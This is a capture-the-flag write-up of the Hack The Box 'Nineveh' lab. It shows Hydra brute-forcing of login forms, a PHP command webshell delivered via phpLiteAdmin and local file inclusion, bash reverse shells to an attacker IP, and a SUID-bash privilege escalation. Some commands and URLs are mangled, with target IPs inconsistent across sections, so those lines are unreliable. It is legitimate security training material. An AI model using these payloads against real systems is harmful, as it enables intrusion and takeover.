# Hack The Box -- Nineveh Writeup
![](images/1.png)
**Target:** Nineveh\
**Hostname:** `nineveh.htb`\
**Target IP:** `10.129.80.19`\


## 1. Reconnaissance

First, I performed an Nmap scan to identify open ports and running
services.
![](images/2.png)
``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ nmap -sC -sV -T4 10.129.80.19
```

**Results:**

  Port   Service   Version
  ------ --------- ---------------
  80     HTTP      Apache 2.4.18
  443    HTTPS     Apache 2.4.18

The HTTPS certificate revealed the hostname `nineveh.htb`.

I added the hostname to `/etc/hosts`.

``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ echo "10.129.80.19 nineveh.htb" | sudo tee -a /etc/hosts
```

## 2. Web Enumeration

I used Gobuster to discover hidden directories on the HTTP service.
![](images/3.png)
``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ gobuster dir -u http://10.129.80.19 \
> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Discovered directory:**

``` text
/department/  (301)
```

I opened the department login page:
![](images/4.png)
``` text
http://nineveh.htb/department/
```

## 3. Brute Force -- Department Login

The department page contained an administrator login form. I used Hydra
with the `rockyou.txt` wordlist to test the administrator credentials.
![](images/5.png)
``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ hydra -l admin \
> -P /usr/share/wordlists/rockyou.txt \
> 10.129.80.19 http-post-form \
> "/department/login.php:username=^USER^&password=^PASS^:Invalid" -t 64
```

**Credentials found:**

``` text
Username: admin
Password: 1q2w3e4r5t
```

After logging in, I discovered a Notes section. The notes contained an
interesting message:

``` text
Have you fixed the login page yet!
hardcoded username and password is really bad idea!

check your secret folder to get in!
figure it out! this is your challenge

Improve the db interface.

~amrois
```
![](images/6.png)
![](images/7.png)
This suggested that there might be another hidden directory and a
database interface.

## 4. HTTPS Enumeration -- phpLiteAdmin

I performed another Gobuster scan against HTTPS.
![](images/9.png)
``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ gobuster dir -k -u https://10.129.80.19 \
> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Discovered directory:**

``` text
/db/  (301)
```

I investigated the database interface and identified it as phpLiteAdmin.

I also searched for known phpLiteAdmin vulnerabilities:
![](images/11.png)

![](images/10.png)
``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ searchsploit phpliteadmin
```

The results included multiple vulnerabilities affecting phpLiteAdmin
versions, including a remote PHP code execution vulnerability in version
1.9.3.

### phpLiteAdmin Brute Force
![](images/12.png)
┌──(iamwhoiam㉿stp369)-[~]
└─$ hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.129.80.19 https-post-form "/db/index.php:password=^PASS^&login=Log+In&proc_login=true:Incorrect" -t 64
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-15 10:15:15
[DATA] max 64 tasks per 1 server, overall 64 tasks, 14344399 login tries (l:1/p:14344399), ~224132 tries per task
[DATA] attacking http-post-forms://10.129.80.19:443/db/index.php:password=^PASS^&login=Log+In&proc_login=true:Incorrect
[STATUS] 1401.00 tries/min, 1401 tries in 00:01h, 14342998 to do in 170:38h, 64 active
[443][http-post-form] host: 10.129.80.19   login: admin   password: password123
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-15 10:16:20
┌──(iamwhoiam㉿stp369)-[~]
└─$

## 5. Exploiting File Inclusion

The Notes functionality used a parameter named `notes`:

``` text
/department/manage.php?notes=files/ninevehNotes.txt
```

This indicated a potential Local File Inclusion (LFI) vulnerability.

I investigated the database directory and used the phpLiteAdmin
functionality to create a PHP file that could be included through the
vulnerable Notes functionality.

The relevant application parameter was:

``` text
manage.php?notes=/var/tmp/ninevehNotes.php
```
Based on SearchSploit exploit 24044.txt, here is a rewritten version of the steps to achieve Remote Code Execution (RCE) via phpLiteAdmin:

Generate a new database whose name ends with .php.
![](images/13.png)
Select the newly created database to switch into it, then add a table containing a single text field and set its default value to a simple PHP webshell.
![](images/14.png)
```
<?php system($_GET["cmd"]);?>
````
![](images/15.png)
![](images/16.png)
Note: Because the database wraps the entire string in single quotes ('), make sure to use double quotes (") inside your PHP payload.

Browse to the resulting file/page to trigger execution.
The PHP file provided command execution through the `cmd` parameter.

I tested command execution using:
![](images/18.png)
``` text
https://10.129.80.19/db/index.php?table=ninevehNotes.php&action=row_view)**[http://10.129.80.19/department/manage.php?notes=/var/tmp/ninevehNotes.php&cmd=whoami
```

**Command execution confirmed:**

``` text
www-data
```

This confirmed that commands were executing under the Apache web server
account.

## 6. Obtaining a Reverse Shell

On my attacking machine, I started a Netcat listener:

``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ sudo nc -lvnp 3369
```

I used the following reverse shell payload:

``` bash
https://10.129.80.19/db/index.php?table=ninevehNotes.php&action=row_view)**[http://10.129.80.19/department/manage.php?notes=/var/tmp/ninevehNotes.php&cmd=```bash
bash -c 'bash -i >%26 /dev/tcp/10.10.14.203/3369 0>%261'
```

After triggering the payload through the vulnerable PHP application, I
received a reverse shell.

``` text
www-data@nineveh:/var/www/html/department$
```


![](images/23.png)
## 7. Capturing the User Flag

![](images/20.png)
![](images/21.png)

**User flag:**

``` text
087f55ff027bafc0d102a462ecae3339
```
## 8. Initial Enumeration

I checked the SUID binaries to identify possible privilege-escalation
paths.

``` bash
www-data@nineveh:/var/www/html/department$ find / -type f -user root -perm -u=s 2>/dev/null
```

Among the results, I found several SUID binaries, including:

``` text
/usr/bin/pkexec
/usr/bin/sudo
/usr/bin/passwd
/bin/mount
/bin/su
```

I continued investigating the machine and its scheduled tasks.

## 9. Privilege Escalation -- www-data to Root

I created a script inside `/tmp` to copy Bash and enable the SUID
permission.
![](images/24.png)
``` bash
www-data@nineveh:/var/www/html/department$ echo '#!/bin/bash' > /tmp/update
www-data@nineveh:/var/www/html/department$ echo 'cp /bin/bash /tmp/rootbash' >> /tmp/update
www-data@nineveh:/var/www/html/department$ echo 'chmod +s /tmp/rootbash' >> /tmp/update
www-data@nineveh:/var/www/html/department$ chmod +x /tmp/update
```

Initially, `/tmp/rootbash` did not exist. After the script was executed
with root privileges, the SUID Bash binary became available.

I executed:

``` bash
rootbash-4.3#$ /tmp/rootbash -p
```

I verified my privileges:

``` bash
rootbash-4.3#$ whoami
```

Output:

``` text
root
```

The important finding was that a script placed in `/tmp` was executed
with root privileges, allowing me to create a SUID Bash binary. The
supplied terminal notes do not show the exact scheduled-task
configuration that executed `/tmp/update`.



## 10. Extracting the SSH Private Key

While investigating the system, I discovered an interesting directory:

``` bash
rootbash-4.3#$ cd /var/www/ssl/secure_notes
rootbash-4.3#$ ls
```

Output:

``` text
index.html
nineveh.png
```

I inspected the PNG file using `strings`.

``` bash
rootbash-4.3#$ strings -n 20 nineveh.png
```
![](images/25.png)
The image contained an embedded RSA private key and an SSH public key
associated with:

``` text
amrois@nineveh.htb
```

This revealed another way to authenticate as the user through SSH.

## 11. SSH Access as amrois

I extracted the private key into a file named `id_rsa` on my attacking
machine and fixed its permissions.

``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ chmod 600 id_rsa
```
![](images/31.png)
```
─[✗]─[iamwhoiam@stp369]─[~]
└──╼ $for i in 571 290 911; do
    nmap -Pn --host-timeout 100 --max-retries 0 -p "$i" 10.129.80.219done
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-15 12:45 IST
Warning: 10.129.80.28 giving up on port because retransmission cap hit (0).
Nmap scan report for nineveh.htb (10.129.80.28)
Host is up.

PORT    STATE    SERVICE
571/tcp filtered umeter

Nmap done: 1 IP address (1 host up) scanned in 1.09 seconds
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-15 12:45 IST
Warning: 10.129.80.28 giving up on port because retransmission cap hit (0).
Nmap scan report for nineveh.htb (10.129.80.28)
Host is up.

PORT    STATE    SERVICE
290/tcp filtered unknown

Nmap done: 1 IP address (1 host up) scanned in 1.09 seconds
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-15 12:45 IST
Warning: 10.129.80.28 giving up on port because retransmission cap hit (0).
Nmap scan report for nineveh.htb (10.129.80.28)
Host is up.

PORT    STATE    SERVICE
911/tcp filtered xact-backup
```
Then I connected through SSH:
![](images/32.png)
``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ ssh -i id_rsa amrois@10.129.80.19
```

The target displayed:

``` text
Ubuntu 16.04.2 LTS
```

I successfully obtained an SSH session as `amrois`.

## 12. Root Reverse Shell

I prepared another reverse shell script from the root Bash environment.

On my attacking machine:

``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $ sudo nc -lvnp 369
```

On the target, as root:

``` bash
rootbash-4.3#$ cd /tmp
rootbash-4.3#$ echo -e '#!/bin/bash\n\nbash -i >& /dev/tcp/10.10.14.203/369 0>&1' > update
rootbash-4.3#$ chmod +x update
```

When the script was executed with root privileges, my Netcat listener
received a connection.

``` text
root@nineveh:~#
```



## 13. Capturing the Root Flag

I navigated to the root directory.
![](images/34.png)
``` bash
root@nineveh:~$ cd /root
root@nineveh:~$ ls
root@nineveh:~$ cat root.txt
```

The directory contained:

``` text
root.txt
test.txt
vulnScan.sh
```

**Root flag:**

``` text
1061c53e8c67b4888cf1bbc1d52515c3
```
![](images/35.png)
## 14. Attack Path Summary

1.  Nmap discovered HTTP (80) and HTTPS (443).
2.  Gobuster discovered `/department/` and `/db/`.
3.  Hydra discovered the department administrator credentials.
4.  Investigated phpLiteAdmin and identified the LFI path.
5.  Leveraged PHP file inclusion to achieve command execution.
6.  Obtained a reverse shell as `www-data`.
7.  Created a SUID Bash binary through a root-executed script.
8.  Retrieved the user flag and extracted an SSH private key from an
    image.
9.  Established SSH access as `amrois`.
10. Obtained a root reverse shell and captured the root flag.

## 15. Lessons Learned

-   HTTP and HTTPS enumeration can reveal different application
    directories.
-   Weak administrator credentials can expose sensitive application
    functionality.
-   Local File Inclusion can become remote command execution when
    combined with an unsafe PHP file.
-   phpLiteAdmin vulnerabilities can provide an entry point into a web
    server.
-   Writable scripts executed by privileged scheduled tasks can lead to
    privilege escalation.
-   Sensitive SSH private keys should never be embedded inside publicly
    accessible images.
-   Inspect unusual files using tools such as `strings`, `file`, and
    `exiftool`.

------------------------------------------------------------------------

